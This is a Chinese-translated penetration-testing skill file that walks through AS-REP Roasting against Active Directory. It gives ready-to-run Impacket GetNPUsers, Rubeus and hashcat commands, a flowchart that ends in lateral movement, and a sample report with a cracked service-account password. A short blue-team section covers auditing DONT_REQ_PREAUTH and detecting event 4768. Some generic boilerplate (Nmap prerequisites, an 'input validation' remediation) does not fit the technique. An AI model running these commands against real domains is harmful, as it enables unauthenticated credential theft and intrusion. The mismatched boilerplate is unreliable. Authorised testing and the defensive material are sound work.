---
name: active-directory-asreproasting
title: Active Directory AS-REP Roasting
description: 执行 AS-REP Roasting，提取并破解显式启用了“不要求 Kerberos 预认证”标志的 Active Directory 用户账户的 NTLM 哈希。此攻击无需攻击者先进行认证，即可生成可恢复的票据授予票据（TGT）。
platforms: [all]
severity_hint: 按实际影响评估（原难度：intermediate）
tags: [active-directory, kerberos, asreproasting, rubeus, impacket, credential-access]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/network/active-directory-asreproasting/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# Active Directory AS-REP Roasting

## 使用场景
- 在进行外部或内部枚举，且你没有任何有效的 Active Directory 凭据（完全未认证的位置），但拥有有效用户名列表时。
- 当管理员通过勾选“不要求 Kerberos 预认证”设置错误配置了用户账户时（通常是为旧版 Linux 集成或损坏的服务封装而做）。
- 作为与 Kerberoasting 并行的次级、更快的凭据提取方法。


## 前置条件
- 可访问目标子网的网络（VPN、pivot 或直接连接）
- 已安装 Nmap 及相关网络扫描工具
- 理解 TCP/IP、常见协议与网络分段
- 在攻击机上拥有 root/管理员权限以进行原始套接字操作

## 工作流程

### 阶段 1：理解机制

```text
# 概念：在 Active Directory 中，默认情况下，当用户请求 Kerberos 票据（TGT）时，
# 必须通过发送用其密码哈希加密的时间戳来证明知道自己的密码
# （这就是预认证）。

# 漏洞：如果某个用户账户启用了“不要求 Kerberos 预认证”，
# 网络上的任何人都可以请求域控制器为该用户签发 TGT。
# DC 会欣然打包 TGT，用该用户的密码哈希加密其中一部分，
# 并将其发送给攻击者。

# 攻击者随后可以离线获取此 AS-REP（认证服务响应）并进行破解。
```

### 阶段 2：未认证的 AS-REP Roasting（Impacket）

```bash
# 概念：在一台没有任何域凭据的 Kali Linux 机器上，我们将用户名列表
# 提供给 DC。如果其中任何一个存在该缺陷，我们就能获得其哈希。

# 1. 向 Impacket 提供用户名字典，以对域控制器进行测试。
impacket-GetNPUsers CORP.LOCAL/ -no-pass -usersfile usernames.txt -format hashcat -dc-ip 192.168.1.100

# 2. 输出分析：
# 如果用户 `SVC_Backup` 存在错误配置，Impacket 会实时下载哈希。
# 输出：`$krb5asrep$23$SVC_Backup@CORP.LOCAL:34f41...`
```

### 阶段 3：已认证发现（Rubeus）

```powershell
# 概念：如果你已经攻陷了一个低权限域用户，就不需要字典。
# 你可以显式查询 LDAP 获取所有错误配置的账户，并自动请求票据。

# 1. 在域加入的机器上执行 Rubeus。
.\Rubeus.exe asreproast /format:hashcat /outfile:hashes.txt

# Rubeus 查询 LDAP 中 `userAccountControl` 包含 `DONT_REQ_PREAUTH`（值 4194304）的账户。
# 它为发现的每一个存在漏洞的账户请求 AS-REP，并输出到文本文件。
```

### 阶段 4：离线破解（Hashcat）

```bash
# 概念：必须解密 AS-REP 哈希才能得到明文密码。

# 1. 识别哈希格式。标准 AS-REP 为 Kerberos 5 AS-REP etype 23（哈希类型 18200）。
# 2. 对提取的文件执行 hashcat。
hashcat -m 18200 -a 0 hashes.txt /usr/share/wordlists/rockyou.txt -O

# 3. 如果用户的密码在字典中，它将被破解。你现在拥有该网络的有效凭据。
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[识别目标域] --> B{你是否有任何有效凭据？}
    B -->|是| C[使用凭据执行 `Rubeus asreproast` 或 `GetNPUsers` 直接查询 LDAP]
    B -->|否| D[收集 OSINT/用户名列表（例如 LinkedIn 抓取、SMB 空会话）]
    D --> E[执行 `GetNPUsers`，提供用户名列表与 `-no-pass`]
    C --> F[提取 AS-REP 哈希]
    E --> F
    F --> G[使用 Hashcat 模块 18200 离线破解]
    G --> H[密码已恢复。横向移动达成。]
```

## 🔵 蓝队检测与防御
- **审计 UserAccountControl**：立即识别并修复任何启用了 `DONT_REQ_PREAUTH` 标志的 Active Directory 账户。使用 PowerShell 审计域：
  `Get-ADUser -Filter {DoesNotRequirePreAuth -eq $True}`。除非特定遗留设备绝对需要，否则完全禁用此要求。
- **强制使用复杂密码**：与 Kerberoasting 一样，如果某个系统必须禁用预认证才能运行，则必须强制相关账户使用 30 个字符以上的随机密码，以在数学上保证其免受离线 Hashcat 字典攻击。
- **Kerberos 异常检测**：配置 SIEM 告警（Windows 事件 ID 4768），当单个 IP 地址在数秒内系统性地为各种账户请求数百张 TGT 票据时触发，该行为与正常的交互式登录流程完全脱节。

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| 预认证（Preauthentication） | 一种 Kerberos 防御机制，要求请求用户在域控制器签发任何票据之前，证明自己知道密码（通过加密时间戳） |
| AS-REP | 认证服务响应；KDC（密钥分发中心）返回给客户端、包含票据授予票据（TGT）的消息 |
| UAC 标志 | UserAccountControl；存储在 Active Directory 中定义用户账户安全属性的位掩码整数 |

## 输出格式
```
渗透测试报告：通过 AS-REP Roasting 的未认证凭据提取
==================================================================================
战术：凭据访问（T1558.004）
严重程度：高危（CVSS 8.1）
目标：`SVC_Jenkins` 账户

描述：
在从未认证状态进行初始边界枚举期间，红队通过 OSINT 收集以及从公开 PDF 中提取元数据，获得了一份有效企业用户名列表。

利用 Impacket 的 `GetNPUsers` 模块，跨越未认证网络边界 targeting 内部域控制器，发现 `SVC_Jenkins` 账户被显式配置为禁用 Kerberos 预认证（`DONT_REQ_PREAUTH`）。

攻击成功请求了 AS-REP 消息，允许离线提取 Kerberos 票据。在 GPU 基础设施上使用基于字典的攻击，关联的 NTLM 密码（`DevOpsRulez123`）在 45 秒内被破解。

影响：
攻击者从黑盒、未认证状态转变为拥有完全有效的域凭据，且未在域控制器上产生登录失败告警。被攻陷的服务账户允许读取源代码仓库。
```

## 🛡️ 修复与缓解策略
- **输入验证：** 对所有输入进行清洗与严格的类型检查。
- **最小权限：** 约束组件的执行边界。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- Ired.team：[AS-REP Roasting](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/as-rep-roasting-using-rubeus-and-impacket)
- Harmj0y：[Roasting AS-REPs](https://www.harmj0y.net/blog/activedirectory/roasting-as-reps/)
- MITRE ATT&CK：[AS-REP Roasting (T1558.004)](https://attack.mitre.org/techniques/T1558/004/)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/network/active-directory-asreproasting/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
